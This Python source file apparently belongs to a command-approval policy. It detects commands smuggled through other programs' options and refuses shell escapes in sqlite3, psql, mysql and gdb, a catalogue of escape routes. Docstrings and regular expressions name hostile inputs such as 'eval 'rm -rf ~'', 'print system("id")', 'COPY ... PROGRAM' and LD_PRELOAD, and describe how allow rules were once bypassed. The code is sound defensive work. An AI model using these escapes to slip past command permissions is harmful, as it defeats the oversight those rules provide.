_SIGNAL_SPEC = re.compile(r"(?:SIG)?[A-Za-z]+[0-9]*|[0-9]+", re.ASCII)


def _other_shell(argv: list[str]) -> list[Inner]:
    """What a shell of :data:`_OTHER_SHELLS` (or a versioned name) runs (1.2.1): the line
    after ``-c`` and the operand it runs after options that follow ``-c``, read as
    :func:`_shell` reads them; it refuses what :func:`_shell` refuses (a program read from
    stdin, a long option it does not know). A script file gives nothing: the shell is
    judged as itself, and held as ``sh FILE`` is (:attr:`_Walk.scripts`)."""
    found: list[Inner] = list(_shell(argv))
    operand = _shell_operand_line(argv)
    if operand is not None and operand not in found:
        found.append(operand)
    return found


#: The time program's options (GNU's and BSD's), 1.2.1.
_TIME = _simple(
    ("-f", "--format", "-o", "--output"),
    _words("-a --append -p --portability -q --quiet -v --verbose -V --version -l -h --help"),
)


def _time(argv: list[str]) -> list[Inner]:
    """The command the time program runs (``/usr/bin/time``, 1.2.1), walked beside it:
    until then an allow rule for ``time`` admitted the command it timed."""
    return list(_TIME(argv))


def _mapfile(argv: list[str]) -> list[Inner]:
    """The callback ``mapfile -C TEXT`` / ``readarray -C TEXT`` evaluates (1.2.1): shell
    text, walked as a line."""
    words = argv[1:]
    for index, word in enumerate(words):
        if word == "--" or not word.startswith("-"):
            break
        if word.startswith("-C"):
            return [word[2:] or (words[index + 1] if index + 1 < len(words) else "")]
    return []


def _sg(argv: list[str]) -> list[Inner]:
    """The command ``sg [-] GROUP [-c] COMMAND`` hands ``/bin/sh -c`` (1.2.1): until then
    it met only the substitution check. With no command sg opens a shell
    (:func:`_opens_a_shell`)."""
    words = argv[1:]
    if words and words[0] == "-":
        words = words[1:]
    words = words[1:]  # the group
    if words and words[0] == "-c":
        words = words[1:]
    return [" ".join(words)] if words else []


def _eval(argv: list[str]) -> list[Inner]:
    """The line ``eval`` runs (1.2.1): its arguments joined with spaces, a leading ``--``
    skipped, as bash reads them. Until then the line met only the substitution check and
    the read check, so ``eval 'rm -rf ~'`` met no deny rule and an allow rule for ``eval``
    admitted whatever it ran."""
    words = argv[1:]
    if words and words[0] == "--":
        words = words[1:]
    return [" ".join(words)] if words else []


def _trap(argv: list[str]) -> list[Inner]:
    """The line ``trap ACTION SIGNAL...`` sets to run (1.2.1): the first operand when a
    signal follows it, or when it is the only one and reads as no signal. ``-l``, ``-p``
    and ``-P`` print, and an action of ``-`` or ``""`` resets or ignores."""
    words = argv[1:]
    while words and words[0].startswith("-") and len(words[0]) > 1 and words[0] != "--":
        if set(words[0][1:]) & set("lpP"):
            return []
        words = words[1:]
    if words and words[0] == "--":
        words = words[1:]
    if not words or words[0] in ("-", ""):
        return []
    if len(words) == 1 and _SIGNAL_SPEC.fullmatch(words[0]):
        return []
    return [words[0]]


def _alias(argv: list[str]) -> list[Inner]:
    """The text each ``alias NAME=VALUE`` defines (1.2.1), judged as a line: it runs where
    the name is used, which the policy does not follow."""
    return [
        value
        for word in argv[1:]
        for name, eq, value in [word.partition("=")]
        if eq and name and not word.startswith("-") and value.strip()
    ]


#: The readers 1.2.1 added: what they walk is text main never walked (:meth:`_Walk.command`).
_NEW_READERS = frozenset(
    {"eval", "trap", "alias", "sg", "time", "toybox", "gfind", "gxargs", "xargs"}
    | {"mapfile", "readarray"}
)

#: Programs whose text 1.2.1 walks as a line beside them (with the other shells,
#: :data:`_OTHER_SHELLS`): their own words keep the reading they had before.
_WALKED_BESIDE = frozenset({"eval", "trap", "alias", "sg", "mapfile", "readarray"})

# ------------------------------------------- options that start a program (1.3.1)
#
# Kiro CLI's CVE-2026-152905 is the class: a user who trusts a program also trusts every
# program its options start. Each reader returns what an option runs, as a line (the
# program runs it with ``sh -c``) or an argv (it execs the value), judged by its own rules.


def _as_program(value: str) -> list[Inner]:
    """A program an option names, which the tool execs as one path: judged as that argv
    and, since a path with spaces is rare and reading more only adds refusals, as a line
    too, so ``'rm -rf /tmp/x'`` meets the rm rule (1.3.1). An empty value runs nothing."""
    return [[value], value] if value.strip() else []


def _sort(argv: list[str]) -> list[Inner]:
    """The program GNU sort's ``--compress-program`` names (1.3.1): sort execs it to
    compress temporary files and again, with ``-d``, to read them back."""
    found, _ = _read_options(argv[1:], "kotST", ("compress-program",), shortest=1)
    return [
        item
        for option, value in found
        if option == "compress-program"
        for item in _as_program(value)
    ]


def _install(argv: list[str]) -> list[Inner]:
    """The program GNU install's ``--strip-program`` names (1.3.2): install runs it on each
    file it installs with ``-s``. ``--strip`` is its own option, never a prefix of this
    one; BSD install reads ``STRIPBIN`` instead (:data:`_FOLLOWED_ENV_VARS`)."""
    found, _ = _read_options(argv[1:], "gmoSt", ("strip-program",), exact=("strip",), shortest=1)
    return [
        item for option, value in found if option == "strip-program" for item in _as_program(value)
    ]


def _split(argv: list[str]) -> list[Inner]:
    """The command GNU split's ``--filter`` runs for each piece, a line: split hands it to
    ``$SHELL -c`` with the piece on stdin (1.3.1), so a filter that is a tool reading its
    commands from stdin (``--filter=sqlite3``) is refused, as one on a pipe is."""
    found, _ = _read_options(argv[1:], "abClnt", ("filter",), shortest=1)
    lines: list[Inner] = [value for option, value in found if option == "filter"]
    for line in lines:
        try:
            filtered = _Walk.of(line).everything
        except (_Unanalyzable, ValueError, TypeError, RecursionError):
            continue  # the line itself is judged, and refused, where it is walked
        if any(argv and _reads_tool_commands(argv) for argv in filtered):
            raise _Unanalyzable("its --filter runs a tool that reads its commands from stdin")
    return lines


def _diff_program(argv: list[str]) -> list[Inner]:
    """The program sdiff's or diff3's ``--diff-program`` names (1.3.1): each execs it."""
    letters = "L" if _program(argv[0]).endswith("diff3") else "Iow"
    found, _ = _read_options(argv[1:], letters, ("diff-program",), shortest=1)
    return [
        item for option, value in found if option == "diff-program" for item in _as_program(value)
    ]


def _cpio(argv: list[str]) -> list[Inner]:
    """The remote shell GNU cpio's ``--rsh-command`` names for a ``host:file`` archive
    (1.3.1), read as tar's is."""
    found, _ = _read_options(argv[1:], "CDEFHIMORW", ("rsh-command",), shortest=1)
    return [
        item for option, value in found if option == "rsh-command" for item in _as_program(value)
    ]


#: dpkg's options that hand a command to ``sh -c`` (1.3.1): before and after it runs, and
#: the logger it feeds its status to.
_DPKG_COMMANDS = ("pre-invoke", "post-invoke", "status-logger")


def _dpkg(argv: list[str]) -> list[Inner]:
    """The commands dpkg's ``--pre-invoke``, ``--post-invoke`` and ``--status-logger`` run,
    each a line (1.3.1). ``--status`` is dpkg's own action, never ``--status-logger``."""
    found, _ = _read_options(argv[1:], "", _DPKG_COMMANDS, exact=("status",), shortest=1)
    return [value for option, value in found if option in _DPKG_COMMANDS]


#: apt's settings that hand a command to ``sh -c`` (1.3.1), read as apt reads a key: any
#: case, and ``KEY::`` (append to the list) or ``KEY::N`` meaning the same list.
_APT_COMMAND_KEYS = tuple(
    key.casefold()
    for key in (
        *("APT::Update::Pre-Invoke", "APT::Update::Post-Invoke"),
        *("APT::Update::Post-Invoke-Success", "DPkg::Pre-Invoke", "DPkg::Post-Invoke"),
        *("DPkg::Post-Invoke-Success", "DPkg::Pre-Install-Pkgs"),
    )
)


def _apt(argv: list[str]) -> list[Inner]:
    """What apt-get's, apt's, apt-cache's and aptitude's ``-o`` / ``--option`` settings run
    (1.3.1). ``-c`` / ``--config-file`` reads a config that can set the same hooks: refused,
    as man's ``-C`` is. apt matches long options in any case, and reads ``-o=KEY=VALUE``
    as ``KEY=VALUE``; ``-a`` takes a value only in apt-get."""
    args = [_lower_long(word) for word in argv[1:]]
    letters = "acot" if _program(argv[0]) == "apt-get" else "cot"
    found, _ = _read_options(args, letters, ("option", "config-file"), shortest=1)
    launched: list[Inner] = []
    for option, value in found:
        if option in ("-c", "config-file"):
            raise _Unanalyzable("it reads an apt config file the policy cannot see")
        if option in ("-o", "option"):
            launched += _apt_setting(value.removeprefix("=") if option == "-o" else value)
    return launched


def _lower_long(word: str) -> str:
    """A ``--NAME[=VALUE]`` word with NAME in lower case, for a program that matches long
    options in any case (apt)."""
    if not word.startswith("--"):
        return word
    name, eq, value = word[2:].partition("=")
    return f"--{name.lower()}{eq}{value}"


def _apt_setting(setting: str) -> list[Inner]:
    """What one apt ``KEY=VALUE`` setting runs: a hook's command (a line), the options it
    passes to dpkg (``DPkg::Options``, read as dpkg's), or a program a key names
    (``Dir::Bin::*``, ``Acquire::*::Proxy-Auto-Detect``, ``APT::Key::GPGVCommand``). A key
    that moves where apt reads its config (``Dir``, ``Dir::Etc*``, ``RootDir``) is refused."""
    key, eq, value = setting.partition("=")
    if not eq:
        return []  # apt refuses a setting with no `=`
    name = re.sub(r"(?:::)+$", "", key.strip().casefold())
    parts = name.split("::")

    def within(prefix: str) -> bool:
        return name == prefix or name.startswith(prefix + "::")

    if any(within(hook) for hook in _APT_COMMAND_KEYS):
        return [value]
    if within("dpkg::options"):
        return _dpkg(["dpkg", value])
    if (
        within("dir::bin")
        or name == "apt::key::gpgvcommand"
        or (parts[0] == "acquire" and parts[-1] == "proxy-auto-detect")
    ):
        return _as_program(value)
    if name in ("dir", "rootdir", "dpkg::path", "dpkg::chroot-directory") or name.startswith(
        "dir::etc"
    ):
        raise _Unanalyzable("its -o moves where apt reads its config or finds dpkg")
    return []


def _trace_output(argv: list[str]) -> list[Inner]:
    """The command an ``strace`` or ``ltrace`` ``-o`` / ``--output`` that starts with ``|``
    or ``!`` pipes the trace into, a line (1.3.1). They stay in :data:`_SHELL_RUNNERS`.
    strace's ``-E NAME=value`` / ``--env`` sets the traced program's environment: a
    dangerous variable there (``LD_PRELOAD``) is refused, as in front of a command."""
    letters = "aADeFlnopsuwx" if _program(argv[0]) == "ltrace" else "abeEIoOpPsSuUX"
    found, _ = _read_options(argv[1:], letters, ("output", "env"), shortest=1)
    for option, value in found:
        if option in ("-E", "env") and _program(argv[0]) == "strace":
            if _dangerous_assignment(value):
                raise _SetsVariable(f"it sets {_variable(value)}")
    return [
        value[1:]
        for option, value in found
        if option in ("-o", "output") and value[:1] in ("|", "!")
    ]


# ------------------------------------------- shell escapes in trusted tools (1.3.1)


#: The tools :func:`_reads_tool_commands` reads (1.3.1).
_STDIN_TOOLS = frozenset({"sqlite3", "psql", "mysql", "mariadb", "gdb", "gdb-multiarch"})


def _runs_a_stdin_tool(argv: list[str], depth: int = 0) -> bool:
    """Whether a runner the walk does not follow (:data:`_SHELL_RUNNERS` and
    :data:`_STDIN_RUNNERS`: ``docker exec``, ``kubectl exec``, ``ssh``) names a tool among
    its words that reads its commands from stdin (1.3.1), as :func:`_opens_a_shell` does
    for a shell: the first such word (the runner runs it; linear), and any word that is
    shell text (``ssh host 'psql -d db'``, ``sh -c 'psql'``), read as a line."""
    runner = _tool_name(argv[0])
    if runner not in _SHELL_RUNNERS and runner not in _STDIN_RUNNERS:
        return False
    if runner == "heroku" and any(word == "pg:psql" for word in argv[1:]):
        return True  # starts a local psql on the same stdin
    first = next(
        (i for i, word in enumerate(argv[1:], start=1) if _tool_name(word) in _STDIN_TOOLS),
        None,
    )
    if first is not None and _reads_tool_commands(argv[first:]):
        return True
    for word in argv[1:]:
        if depth < 3 and any(c.isspace() for c in word) and any(t in word for t in _STDIN_TOOLS):
            try:
                inner = _Walk.of(word).everything
            except (_Unanalyzable, ValueError, TypeError, RecursionError):
                return True  # text the runner hands a shell, which the policy cannot read
            if any(
                a and (_reads_tool_commands(a) or _runs_a_stdin_tool(a, depth + 1)) for a in inner
            ):
                return True
    return False


#: Runners beside :data:`_SHELL_RUNNERS` whose words name a command that gets the line's
#: stdin (1.3.1): container and remote shells the shell list does not name.
_STDIN_RUNNERS = frozenset(
    {"docker-compose", "lxc", "incus", "oc", "nerdctl", "vagrant", "gcloud", "heroku", "sh"}
    | {"bash", "zsh", "dash", "ksh"}
)


def _tool_name(word: str) -> str:
    """A program's name for the 1.3.1 tool checks: :func:`_program`'s, or the base name of
    a path outside the system directories (``/usr/lib/postgresql/16/bin/psql``), since
    reading such a path as the tool only adds refusals."""
    program = _program(word)
    if "/" in program:
        base = program.rsplit("/", 1)[1]
        if base in _STDIN_TOOLS or base in _RC_FILE_TOOLS or base in _LAUNCHING_131:
            return base
    return program


#: How many values each sqlite3 option takes (1.3.1).
_SQLITE_VALUES = (
    dict.fromkeys(
        ("cmd", "init", "separator", "newline", "nullvalue", "vfs", "mmap", "maxsize", "escape"), 1
    )
    | dict.fromkeys(("lookaside", "pagecache", "heap"), 2)
    | {"nonce": 1, "screenwidth": 1}
)
#: psql's options that take a value, long and short (1.3.1).
_PSQL_LONG: tuple[str, ...] = (
    "command",
    "dbname",
    "file",
    "field-separator",
    "host",
    "log-file",
    "output",
)
_PSQL_LONG += ("port", "pset", "record-separator", "table-attr", "username", "set", "variable")
#: mysql's options that take a value, as far as they matter for reading -e (1.3.1).
_MYSQL_LONG: tuple[str, ...] = (
    "execute",
    "host",
    "user",
    "port",
    "socket",
    "database",
    "init-command",
)
_MYSQL_LONG += ("default-character-set", "character-sets-dir", "connect-timeout", "tee")
_MYSQL_LONG += ("defaults-file", "defaults-extra-file", "defaults-group-suffix", "prompt")
_MYSQL_LONG += ("plugin-dir", "default-auth", "delimiter", "ssl-ca", "ssl-cert", "ssl-key")
_MYSQL_LONG += ("ssl-mode", "protocol", "bind-address", "max-allowed-packet")


def _marker_in_commands(argv: list[str], marker: str, tool: str) -> bool:
    """Whether the text ``find -exec`` or ``xargs -I`` puts in place of ``marker`` lands
    where the tool reads commands (1.3.1): sqlite3's SQL operands after the database and
    its ``-cmd`` values, psql's ``-c``, mysql's ``-e``. A database name is no command."""
    words = argv[1:]
    if tool == "sqlite3":
        operands: list[str] = []
        index = 0
        while index < len(words):
            word = words[index]
            name = word.lstrip("-") if word.startswith("-") else None
            if name is None:
                operands.append(word)
            elif name == "cmd" and index + 1 < len(words) and marker in words[index + 1]:
                return True
            else:
                index += _SQLITE_VALUES.get(name, 0)
            index += 1
        return any(marker in operand for operand in operands[1:])
    if tool == "psql":
        found, _ = _read_options(words, "cdfhLoPpTUvFR", _PSQL_LONG, shortest=1)
        return any(marker in v for o, v in found if o in ("-c", "command"))
    normalized = [_mysql_long(w) for w in words]
    found, _ = _read_options(normalized, "eDhPSu", _MYSQL_LONG)
    return any(marker in v for o, v in found if o in ("-e", "execute"))


def _reads_tool_commands(argv: list[str]) -> bool:
    """Whether a tool whose commands can run a shell reads them from stdin (1.3.1):
    sqlite3 with no SQL argument, psql with no ``-c`` / ``-f`` (or ``-f -``), mysql or
    mariadb with no ``-e``, gdb."""
    program = _tool_name(argv[0])
    words = argv[1:]
    if program == "sqlite3":  # stdin is read unless SQL follows the database
        operands: list[str] = []
        index = 0
        while index < len(words):
            name = words[index].lstrip("-") if words[index].startswith("-") else None
            if name is None:
                operands.append(words[index])
            else:
                index += _SQLITE_VALUES.get(name, 0)
            index += 1
        return len(operands) <= 1
    if program == "psql":
        found, _ = _read_options(words, "cdfhLoPpTUvFR", _PSQL_LONG, shortest=1)
        given = [(o, v) for o, v in found if o in ("-c", "command", "-f", "file")]
        return not given or any(
            v == "-" or _STDIN_FILE.fullmatch(v) for o, v in given if o in ("-f", "file")
        )
    if program in ("mysql", "mariadb"):
        normalized = [_mysql_long(w) for w in words]
        found, _ = _read_options(normalized, "eDhPSu", _MYSQL_LONG)
        if not any(o in ("-e", "execute") for o, _ in found):
            return True
        # my_getopt hands the next word to any option that takes a value, and the table
        # above is not every one (`--histignore -e x`): a long option with no `=` before
        # the -e may have taken it
        first = next(
            (
                i
                for i, w in enumerate(normalized)
                if w in ("-e", "--execute") or w.startswith(("-e", "--execute="))
            ),
            len(normalized),
        )
        return any(
            w.startswith("--") and "=" not in w and w[2:] not in _MYSQL_LONG
            for w in normalized[:first]
        )
    if program in ("gdb", "gdb-multiarch"):
        return True  # gdb reads commands from a stdin that is not a terminal, -batch or not
    return False


#: A shell expansion in a value a reader must read whole: the policy cannot see the text.
_SHELL_EXPANSION = re.compile(r"\$[A-Za-z_{(\[0-9@*]|`")


def _unreadable(value: str, option: str) -> None:
    if _SHELL_EXPANSION.search(value):
        raise _Unanalyzable(f"its {option} holds a shell expansion the policy cannot read")


def _gdb(argv: list[str]) -> list[Inner]:
    """Refuse a gdb option that runs a gdb command the policy does not read as read-only
    (``-ex`` / ``--eval-command``, ``-iex`` / ``--init-eval-command``, ``-eiex`` /
    ``--early-init-eval-command``: only :func:`_gdb_command_allowed` commands pass), a
    command file (``-x`` / ``--command``, ``-ix``, ``-eix``) and ``-D`` /
    ``--data-directory``, which loads gdb's Python from that directory (1.3.1). gdb reads
    long options with one dash or two and takes a unique prefix. Every word is read,
    ``--args`` and ``--`` included: an option's value may be either. When a command starts
    the program (``run``, ``start``), the program is what gdb launches: the words after
    ``--args``, else the first operand, judged as a command."""
    args = argv[1:]
    index = 0
    runs = False
    operands: list[str] = []
    programs: list[str] = []
    while index < len(args):
        word = args[index]
        if word in ("--args", "-args"):
            # the words after it are the program and its arguments, never gdb's options
            return [args[index + 1 :]] if runs and args[index + 1 :] else []
        if word.startswith("-") and len(word) > 1 and word != "--":
            name, eq, value = word.lstrip("-").partition("=")
            if name == "D" or (len(name) >= 2 and "data-directory".startswith(name)):
                raise _Unanalyzable("it loads gdb's Python from a directory the policy cannot see")
            kind = _gdb_option(name)
            if kind is not None:
                if not eq:
                    index += 1
                    value = _value_at(args, index, word)
                if kind == "file" or name.startswith("x") and len(name) > 1:
                    raise _Unanalyzable("it runs gdb commands from a file")
                # gdb's own `$sp` and `$1` are values, not shell text, and a shell value
                # that replaces the command's name fails the allowlist below
                if not _gdb_command_allowed(value):
                    raise _Unanalyzable("it runs a shell command (gdb shell)")
                runs = runs or value.strip().split(None, 1)[:1] in ([n] for n in _GDB_RUN)
            else:
                takes = _gdb_value_option(name)
                if takes is not None:
                    if not eq:
                        index += 1  # its value, which is no operand
                        value = _value_at(args, index, word)
                    if takes in ("exec", "se"):
                        programs.append(value)  # the file gdb runs
        elif word != "--":
            operands.append(word)
        index += 1
    if not runs:
        return []
    return [[program] for program in (*programs, *operands[:1])]


#: gdb's options whose value is the next word (1.3.1), besides the command options, by
#: their full long name and short letter; getopt_long_only takes a unique prefix of the
#: long ones (``--sym``). The first word left over is the program gdb debugs.
_GDB_VALUE_LONG: tuple[str, ...] = (
    "directory",
    "cd",
    "pid",
    "core",
    "exec",
    "symbols",
    "se",
    "tty",
)
_GDB_VALUE_LONG += ("interpreter", "baud", "ui", "annotate")
_GDB_VALUE_SHORT = {"d": "directory", "p": "pid", "c": "core", "e": "exec", "s": "symbols"}
_GDB_VALUE_SHORT |= {"b": "baud", "l": "timeout", "i": "interpreter"}


def _gdb_value_option(name: str) -> str | None:
    """The option a gdb word names that takes a value, by its full name, or None."""
    if name in _GDB_VALUE_SHORT:
        return _GDB_VALUE_SHORT[name]
    if name in _GDB_VALUE_LONG:
        return name
    matches = [long for long in _GDB_VALUE_LONG if len(name) >= 2 and long.startswith(name)]
    return matches[0] if matches else None


def _gdb_option(name: str) -> str | None:
    """``"command"`` for an option that runs one gdb command, ``"file"`` for one that
    runs a command file, else None (1.3.1; gdb 11's early-init options included)."""
    if (
        name in ("ex", "iex", "eiex")
        or (name.startswith("early-init-e") and "early-init-eval-command".startswith(name))
        or (name.startswith("ev") and "eval-command".startswith(name))
        or (name.startswith("init-e") and "init-eval-command".startswith(name))
    ):
        return "command"
    if (
        name in ("x", "ix", "eix")
        or (name.startswith("early-init-c") and "early-init-command".startswith(name))
        or name.startswith("x")
        or (len(name) >= 3 and "command".startswith(name))
        or (name.startswith("init-c") and "init-command".startswith(name))
    ):
        return "file"
    return None


#: gdb commands read as read-only (1.3.1): an ``-ex`` naming any other is refused, since
#: gdb has many ways to run a shell command (``shell``, ``!``, ``pipe``, ``python``,
#: ``eval``, ``with ... --``, ``alias``, ``make``, ``call system(...)``).
_GDB_READ_ONLY = frozenset(
    {"bt", "backtrace", "where", "info", "i", "show", "list", "l", "frame", "f", "up"}
    | {"down", "x", "quit", "q", "disassemble", "echo", "ptype", "whatis"}
    | {"continue", "c", "next", "n", "step", "s", "finish", "kill", "k", "stepi", "si"}
    | {"nexti", "ni", "delete", "d", "disable", "enable"}
)
#: Commands read as read-only when their text holds no ``(``: an expression gdb evaluates
#: may call a function in the program (``print system("id")``).
_GDB_EXPRESSIONS = frozenset({"print", "p", "output", "inspect", "break", "b", "tbreak"})
#: Commands that take a /FMT straight after their name (``x/10x $sp``, ``p/x var``).
_GDB_FORMAT = frozenset({"x", "print", "p", "output", "inspect"})
#: Commands that start the program, read only with no arguments: gdb hands those to a shell.
_GDB_RUN = frozenset({"run", "r", "start", "starti"})
#: ``set`` settings read as read-only.
_GDB_SETTINGS = frozenset(
    {"pagination", "confirm", "print", "width", "height", "style", "listsize"}
    | {"disassembly-flavor"}
)


def _gdb_command_allowed(command: str, depth: int = 0) -> bool:
    """Whether one gdb command is read-only: its name (gdb reads ``[A-Za-z0-9_.-]``) in
    :data:`_GDB_READ_ONLY`, an expression command with no ``(``, ``run`` with no
    arguments, a ``set`` of a listed setting, or ``thread apply ...`` of such a command."""
    text = command.strip()
    match = re.match(r"[A-Za-z0-9_.-]+", text)
    if match is None or depth > 4:
        return False
    name, rest = match.group(0), text[match.end() :]
    # gdb ends a command's name at any other character (`shell"rm"`, `python(`); only
    # x and the print family take a /FMT right after it
    if rest[:1] not in ("", " ", "\t", "/") or (rest[:1] == "/" and name not in _GDB_FORMAT):
        return False
    rest = rest.strip()
    if name != "echo" and ("(" in rest or "$_" in rest):
        return False  # an expression, which may call a function (`x/d $_shell("...")`)
    if name in ("frame", "f") and rest.split(None, 1)[:1] == ["apply"]:
        return False  # `frame apply all -q shell ...` runs any command
    if name in _GDB_READ_ONLY:
        return True
    if name in _GDB_EXPRESSIONS:
        return "(" not in rest and " if" not in f" {rest}"
    if name in _GDB_RUN:
        return not rest
    if name == "set":
        setting = rest.split(None, 1)[0] if rest else ""
        return setting in _GDB_SETTINGS
    if name == "thread":
        applied = re.match(r"apply\s+(?:all|[0-9\s-]+)\s+(?:-\S+\s+)*(?:--\s+)?(.+)", rest)
        return applied is not None and _gdb_command_allowed(applied.group(1), depth + 1)
    return False


#: psql meta-commands that run a shell command or pipe into one, and a ``COPY ... PROGRAM``.
_PSQL_SHELL = re.compile(
    r"\\!|\\(?:o|out|g|gx|w|write)\b[^\S\n]*['\":|]|\\(?:i|ir|include|include_relative)\b",
    re.IGNORECASE,
)
_COPY = re.compile(r"\bcopy\b", re.IGNORECASE)
_PROGRAM = re.compile(r"\bprogram\b", re.IGNORECASE)


def _psql(argv: list[str]) -> list[Inner]:
    """Refuse a psql ``-c`` / ``--command`` that runs a shell command (``\\!``, a ``\\o`` /
    ``\\g`` / ``\\w`` into a pipe, ``COPY ... PROGRAM``), 1.3.1. An ``-o`` / ``--output``
    that starts with ``|`` pipes psql's output into a command, a line. ``-f`` stays."""
    found, _ = _read_options(argv[1:], "cdfhLoPpTUvFR", _PSQL_LONG, shortest=1)
    launched: list[Inner] = []
    for option, value in found:
        if option in ("-c", "command"):
            _unreadable(value, "-c")
            if _PSQL_SHELL.search(value) or (_COPY.search(value) and _PROGRAM.search(value)):
                raise _Unanalyzable("it runs a shell command (psql \\!)")
        elif option in ("-o", "output") and value.startswith("|"):
            launched.append(value[1:])
    return launched


#: mysql client commands that run a shell command, set a pager or read a command file,
#: at the start of a statement (1.3.1).
#: A statement's end, where mysql reads a client command's word (``;``, ``\\g``, ``\\G``, a
#: newline), and a comment it skips before one.
_MYSQL_STATEMENT_END = re.compile(r";|\\[gG]|\n")
_MYSQL_SHELL = re.compile(r"\\!|^system\b", re.IGNORECASE)
_MYSQL_PAGER = re.compile(r"\\P|^pager\b", re.IGNORECASE)
_MYSQL_SOURCE = re.compile(r"\\\.|^source\b", re.IGNORECASE)


def _mysql_statements(text: str) -> None:
    """Refuse a mysql client command in ``text`` (1.3.1): a backslash command that runs,
    pages, reads a file or moves the delimiter (``\\!``, ``\\P``, ``\\.``, ``\\d``)
    anywhere, a word command (``system``, ``pager``, ``source``, ``delimiter``) at a
    statement's start after a comment, and ``LOAD DATA LOCAL INFILE``, which reads a file
    here. Comments are read as mysql reads them, outside string literals."""
    if any(command in text for command in ("\\!", "\\P", "\\.", "\\d")):
        raise _Unanalyzable("it runs a shell command (mysql system)")
    if re.search(r"\blocal\s+infile\b", text, re.IGNORECASE):
        raise _Unanalyzable("it reads a local file (mysql load data local)")
    for statement in _MYSQL_STATEMENT_END.split(_without_mysql_comments(text)):
        head = statement.lstrip()
        if _MYSQL_SHELL.match(head):
            raise _Unanalyzable("it runs a shell command (mysql system)")
        if _MYSQL_PAGER.match(head):
            raise _Unanalyzable("it sets a pager command (mysql pager)")
        if _MYSQL_SOURCE.match(head):
            raise _Unanalyzable("it runs mysql commands from a file (mysql source)")
        if re.match(r"delimiter\b", head, re.IGNORECASE):
            raise _Unanalyzable("it changes mysql's delimiter")


def _without_mysql_comments(text: str) -> str:
    """``text`` with its comments (``/* */``, ``-- ``, ``#``) replaced by a space, read in
    one pass that skips string literals, as mysql's client does; an unclosed comment runs
    to the end (1.3.1, linear: a regex was quadratic on unclosed ``/*``)."""
    out: list[str] = []
    index, quote = 0, ""
    while index < len(text):
        char = text[index]
        if quote:
            out.append(char)
            if char == "\\" and index + 1 < len(text):
                out.append(text[index + 1])
                index += 1
            elif char == quote:
                quote = ""
        elif char in "'\"`":
            quote = char
            out.append(char)
        elif text.startswith("/*", index) and text[index + 2 : index + 3] not in ("!", "+"):
            # mysql runs a /*! version comment's or a /*+ hint's text, so it is no comment
            end = text.find("*/", index + 2)
            index = len(text) if end < 0 else end + 1
            out.append(" ")
        elif char == "#" or text.startswith("-- ", index):
            end = text.find("\n", index)
            index = len(text) if end < 0 else end - 1
            out.append(" ")
        else:
            out.append(char)
        index += 1
    return "".join(out)


def _mysql_long(word: str) -> str:
    """A long option as mysql's my_getopt reads it: ``--loose-``, ``--skip-``,
    ``--enable-``, ``--disable-`` and ``--maximum-`` in front of its name, as many times as
    given, and MariaDB's ``_`` for ``-`` (1.3.1)."""
    if not word.startswith("--"):
        return word
    name, eq, value = word[2:].partition("=")
    name = name.replace("_", "-")
    stripped = True
    while stripped:
        stripped = False
        for prefix in ("loose-", "skip-", "enable-", "disable-", "maximum-"):
            if name.startswith(prefix) and len(name) > len(prefix):
                name, stripped = name[len(prefix) :], True
    return f"--{name}{eq}{value}"


def _mysql(argv: list[str]) -> list[Inner]:
    """Refuse a mysql or mariadb ``-e`` / ``--execute`` that runs a shell command
    (``system``, ``\\!``), sets a pager or ``source``s a file, and an option file the
    policy cannot see (``--defaults-file``, ``--defaults-extra-file``), 1.3.1.
    ``--pager=CMD`` is the command mysql pipes its output into, a line."""
    found, _ = _read_options(
        [_mysql_long(word) for word in argv[1:]],
        "eDhPSu",
        _MYSQL_LONG,
        optional="p",
        optional_names=("pager",),
        shortest=1,
    )
    launched: list[Inner] = []
    for option, value in found:
        if option in ("-e", "execute"):
            _unreadable(value, "-e")
            _mysql_statements(value)
        elif option in ("defaults-file", "defaults-extra-file"):
            raise _Unanalyzable("it reads a mysql option file the policy cannot see")
        elif option in ("plugin-dir", "default-auth"):
            raise _Unanalyzable("it loads mysql client plugins the policy cannot see")
        elif option == "delimiter":
            raise _Unanalyzable("it changes mysql's delimiter")
        elif option == "pager" and value:
            launched.append(value)
    return launched


#: sqlite3 dot-commands that run a shell command, load code or read commands from a file
#: (1.3.1), with the shortest prefix the shell takes for each.
_SQLITE_SHELL_COMMANDS: tuple[tuple[str, int], ...] = (
    ("shell", 2),
    ("system", 2),
    ("load", 2),
    ("read", 2),
)
_SQLITE_SHELL_COMMANDS += (("archive", 2), ("selftest", 4))
#: sqlite3 shell functions that run an editor, load code, or read or write a file, in any
#: spelling SQL takes for a name (quoted, bracketed, before a comment).
_SQLITE_FUNCTIONS = re.compile(
    r"(?<![A-Za-z0-9_$])[\"'`\[]?(?:edit|load_extension|readfile|writefile|fts3_tokenizer"
    r"|fsdir|lsdir|zipfile|sqlar_compress|sqlar_uncompress|sha3_query)\b",
    re.IGNORECASE,
)
#: Its dot-commands whose argument may name a pipe to a command.
_SQLITE_PIPE_COMMANDS = ("output", "once", "read", "import", "open", "excel")


def _sqlite3(argv: list[str]) -> list[Inner]:
    """Refuse a sqlite3 argument or ``-cmd`` value that runs a shell command (``.shell``,
    ``.system``), loads an extension (``.load``), pipes through a command (``.output
    |CMD``, ``.read |CMD``...) or calls ``edit()``, and ``-init``, which reads commands
    from a file (1.3.1). Every word that is no option is read, the database's too."""
    args = argv[1:]
    index = 0
    while index < len(args):
        word = args[index]
        name = word.lstrip("-") if word.startswith("-") and len(word) > 1 else ""
        if name == "init":
            raise _Unanalyzable("it runs sqlite3 commands from a file (-init)")
        if name.startswith("A") or name == "archive":  # sqlite3 matches -A by prefix
            raise _Unanalyzable("it runs sqlite3's archive mode (-A)")
        if name == "cmd":
            index += 1
            _sqlite_text(_value_at(args, index, word))
        elif not name:
            _sqlite_text(word)
        index += 1
    return []


def _sqlite_unescape(text: str) -> str:
    """``text`` with the escapes sqlite3's ``resolve_backslashes`` decodes (octal ``\\NNN``
    and the C letters) decoded, for the pipe test (1.3.1)."""
    letters = {"a": "\a", "b": "\b", "t": "\t", "n": "\n", "v": "\v", "f": "\f", "r": "\r"}

    def decode(match: re.Match[str]) -> str:
        body = match.group(1)
        if body[0] in "01234567":
            return chr(int(body, 8) & 0xFF)
        return letters.get(body, body)

    return re.sub(r"\\([0-7]{1,3}|.)", decode, text)


def _sqlite_text(text: str) -> None:
    _unreadable(text, "SQL")
    if _SQLITE_FUNCTIONS.search(text):
        raise _Unanalyzable("it runs an editor command or loads code (sqlite3 edit())")
    for line in text.splitlines() or [""]:
        stripped = line.lstrip()
        if not stripped.startswith("."):
            continue
